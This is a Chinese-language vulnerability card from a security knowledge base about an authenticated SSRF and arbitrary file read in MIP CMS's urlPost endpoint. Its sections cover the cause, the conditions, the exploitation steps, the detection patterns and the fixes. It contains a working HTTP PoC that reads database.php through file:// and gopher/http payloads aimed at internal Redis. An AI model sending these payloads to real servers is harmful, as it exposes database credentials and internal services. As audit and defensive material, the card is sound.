---
id: web-generic-ssrf-mip-cms-admin-urlpost-postaddress-curl-file-read
title: MIP 建站系统后台 ApiAdminDomainSettings/urlPost 的 postAddress 直入 cURL：file:// 协议读任意文件与内网 SSRF
type: scenario
domain: web
path: web/generic/ssrf
technique: mip-cms-admin-urlpost-postaddress-curl-ssrf-file-read
tags:
- php
- ssrf
- curl
- cms
- file-read
- thinkphp
- source-audit
- mip
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1202
  verified_at: '2026-12-14T01:29:24+08:00'
  notes: 已对照原文全文及全部2张截图核对：后台登录页与 POST /index.php?s=/setting/ApiAdminDomainSettings/urlPost 的 postAddress=file:///C:\phpStudy\PHPTutorial\WWW\app\database.php 请求、响应回显 database.php 配置均一致；卡片对 urlPost 代码流程、type=realtime/batch 熊掌号分支、CURLOPT_URL/POST/RETURNTRANSFER/POSTFIELDS 的描述准确；原文未给受影响版本区间，5.0.5 仅为测试环境，未填 affected_versions 正确；与 thinkphp5/cscms/php-curl file 协议卡触发入口不同，非同链；未验证点为未实际复现
url: /docs/web/generic/ssrf/web-generic-ssrf-mip-cms-admin-urlpost-postaddress-curl-file-read/
draft: false
kb_aliases:
- MIP 建站系统 SSRF
- mipjz SSRF
- ApiAdminDomainSettings urlPost
- postAddress curl
- cURL file 协议读文件
- ThinkPHP 后台 SSRF
---

## 一句话结论

MIP 建站系统后台推送接口 `app/setting/controller/ApiAdminDomainSettings.php` 的 `urlPost` 把 POST 参数 `postAddress` 仅做 `trim` 后直接作为 cURL 的 `CURLOPT_URL` 发起请求且回显响应，攻击者（登录后台后）可传 `file:///` 读取服务器任意文件（原文读取 `app/database.php` 得到数据库账号密码），也可传内网 `http://` 地址做内网探测与攻击。

## 原理

- **入口**：ThinkPHP 路由 `POST /index.php?s=/setting/ApiAdminDomainSettings/urlPost` 进入 `urlPost(Request $request)`；该方法先取 `$postAddress = input('post.postAddress')`，为空则报错，随后 `$api = trim($postAddress)`。
- **唯一的“校验”**：仅当 URL 字符串包含 `type=realtime` 或 `type=batch` 时检查是否开启熊掌号（`siteInfo.guanfanghaoStatus`），否则直接放行；这不是对 URL 协议、主机或内网地址的过滤。
- **cURL 请求**：取 `$url = input('post.url')`（为空则报错），`$urls[] = $url`，然后 `curl_init()` 并设置 `CURLOPT_URL => $api`、`CURLOPT_POST => true`、`CURLOPT_RETURNTRANSFER => true`、`CURLOPT_POSTFIELDS => implode("\n", $urls)`、`Content-Type: text/plain`，`curl_exec($ch)` 的响应内容会返回给请求者。
- **为什么能读文件**：`CURLOPT_URL` 完全由 `postAddress` 控制，libcurl 默认支持 `file://` 协议，`file:///C:\...\app\database.php` 会被 cURL 当作本地文件读取（原文在 PHP 环境实测响应回显了 ThinkPHP 的 `database.php` 内容，含 hostport/database/username/password）。
- **为什么是 SSRF**：请求由 Web 服务器发起，`http://127.0.0.1:port/`、内网网段地址都可被服务器访问，可用于探测/攻击内网服务；`CURLOPT_RETURNTRANSFER` 使响应内容回显，属非盲 SSRF。
- **前提**：该接口在后台 `setting` 模块，需要登录管理员会话；因此是后台 SSRF 而非前台未授权。

## 触发条件

- 已登录 MIP 建站系统后台（原文环境 v5.0.5，管理员账号）。
- 目标 PHP 启用 cURL 扩展，libcurl 未禁用 `file://` 等协议（PHP cURL 默认可用 file 协议；若编译期限制协议则失效）。
- `postAddress` 非空且 `url` 非空（否则在请求 cURL 前就报错返回）。
- 读取本地文件要求进程对目标文件有读权限；内网 SSRF 要求服务器到目标网络可达。

## 利用步骤

1. 登录后台，进入任意页面获取有效会话（原文使用管理员账号登录）。
2. 向 `POST /index.php?s=/setting/ApiAdminDomainSettings/urlPost` 发送表单：`postAddress=file:///<目标文件绝对路径>&url=test&id=test`。
3. 读取响应体：cURL 返回的文件内容直接回显（原文成功读出 `app/database.php` 的数据库配置）。
4. 内网探测/攻击：把 `postAddress` 换成 `http://127.0.0.1:<port>/`、内网主机 URL 等，按响应内容/耗时判断服务与结果。
5. 需要其它协议时尝试 `gopher://`、`dict://` 等（取决于目标 libcurl 编译支持的协议集），可组合内网服务利用。

## PoC

```http
POST /index.php?s=/setting/ApiAdminDomainSettings/urlPost HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: <后台会话>

postAddress=file:///C:\phpStudy\PHPTutorial\WWW\app\database.php&url=test&id=test
```

```text
# 内网探测示例
postAddress=http://127.0.0.1:6379/&url=test&id=test
# 若 libcurl 支持 gopher，可进一步构造内网协议交互
postAddress=gopher://127.0.0.1:6379/_INFO&url=test&id=test
```

## 变体与关联

- 关联：[[web-generic-ssrf-cscms-admin-collect-cjurl-curl]]——同为 CMS 后台把 URL 参数直接交给 cURL 的 SSRF，但产品与参数不同（cjurl/采集 vs postAddress/推送）。
- 关联：[[upload-api-fileurl-ssrf-file-read]]——`file://` 型 SSRF 读文件的同类原语。
- 变体：同控制器/同类“推送接口”通常还有其它把地址参数传给 cURL 的方法，审计 `ApiAdminDomainSettings.php` 内所有 `curl_setopt` 调用点即可扩展。
- 变体：若 `CURLOPT_FOLLOWLOCATION` 或协议集不同，可利用面变化（重定向到内网、gopher/dict 协议）；`CURLOPT_RETURNTRANSFER` 关闭时转为盲 SSRF。
- 边界：后台鉴权是主要限制；若后台存在弱口令/会话问题，可组合成未授权入口。

## 检测与防御

- 检测：`/index.php?s=/setting/ApiAdminDomainSettings/urlPost` 的 `postAddress` 含 `file://`、`gopher://`、`dict://`、内网 IP/127.0.0.1 等特征；Web 进程对本地敏感文件的读取与异常出站连接；cURL 错误日志中的协议异常。
- 防御：对 `postAddress` 做协议白名单（仅 http/https）与主机/IP 白名单，禁止内网地址与 `file://`；在 PHP 层用 `CURLOPT_PROTOCOLS` 限制允许协议；后台接口加 CSRF 与权限校验；升级修复版本。
- 加固：WAF 拦截 URL 参数中的 `file://`/`gopher://`/`dict://` 与内网地址；限制 Web 进程出网与文件读权限；监控后台异常请求。
